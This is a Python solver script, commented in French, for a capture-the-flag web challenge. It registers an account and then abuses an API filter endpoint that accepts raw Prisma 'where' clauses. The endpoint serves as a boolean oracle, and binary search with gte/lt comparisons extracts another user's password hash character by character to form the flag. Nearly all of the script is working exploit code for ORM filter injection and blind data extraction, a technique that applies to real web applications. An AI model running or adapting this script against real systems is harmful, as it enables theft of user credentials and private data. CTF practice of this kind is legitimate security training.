#!/usr/bin/env python3
"""Elden Lord: The Two Halves (id 116) — solveur.

Le filtre des marchands POST /api/filter applique le `where` Prisma fourni au
modèle Item. La relation `seller` permet de tester les champs du vendeur
(vendeur Radagon = sellerId 6) sans jamais les recevoir dans la réponse :
c'est un oracle booleen (la réponse est non vide si la condition matche).
On extrait le champ password de Radagon caractère par caractère par recherche
binaire (opérateurs gte/lt avec borne de préfixe), sans jamais utiliser
startsWith (LIKE), et on obtient le secret : 32 caractères hexadécimaux.
"""
import requests, urllib3, sys, time
urllib3.disable_warnings()

BASE = sys.argv[1] if len(sys.argv) > 1 else "https://web-elden-lord.challenges.bsides.shellmates.club"

def main():
    s = requests.Session(); s.verify = False; s.headers.update({"Connection": "close"})
    def req(method, path, **kw):
        last = None
        for i in range(20):
            try:
                return s.request(method, BASE + path, timeout=15, **kw)
            except Exception as e:
                last = e; time.sleep(0.25 * (i + 1))
        raise last
    # Compte joueur requis pour /api/filter (inscription puis login auto).
    import secrets, json
    u = "tarn" + secrets.token_hex(3); pw = "Password123"; em = u + "@x.com"
    req("POST", "/register", data={"username": u, "email": em, "password": pw})
    print("[*] compte créé:", u)

    def oracle(cond):
        where = {"sellerId": 6, "seller": {"is": {"password": cond}}}
        r = req("POST", "/api/filter", json={"filter": {"where": where}})
        if r.status_code != 200:
            raise RuntimeError((r.status_code, r.text[:200]))
        return len(r.json()) > 0

    def next_prefix(p):
        arr = list(p)
        while arr:
            c = ord(arr[-1])
            if c < 0x10FFFF:
                arr[-1] = chr(c + 1); return "".join(arr)
            arr.pop()
        return None

    def ge(p, ch):
        cond = {"gte": p + ch}; up = next_prefix(p)
        if up: cond["lt"] = up
        return oracle(cond)

    p = ""
    print("[*] extraction du champ seller(6).password...")
    while len(p) < 64:
        if p and oracle({"equals": p}):
            break
        cond = {"gte": p, "gt": p}; up = next_prefix(p)
        if up: cond["lt"] = up
        if not oracle(cond): break
        # On sait que le secret est hexadécimal (on vérifie dynamiquement).
        lo, hi = 32, 126
        # recherche binaire sur les codes ASCII imprimables
        if not ge(p, chr(lo)):
            raise RuntimeError("caractère hors ASCII imprimable")
        while lo < hi:
            mid = (lo + hi + 1) // 2
            if ge(p, chr(mid)): lo = mid
            else: hi = mid - 1
        p += chr(lo)
        print(f"  {p!r}", flush=True)
    print("[+] secret extrait:", p, f"({len(p)} caractères)")
    flag = "shellmates{" + p + "}"
    print("[+] FLAG:", flag)
    open("two_halves_flag.txt", "w").write(flag + "\n")

if __name__ == "__main__":
    main()
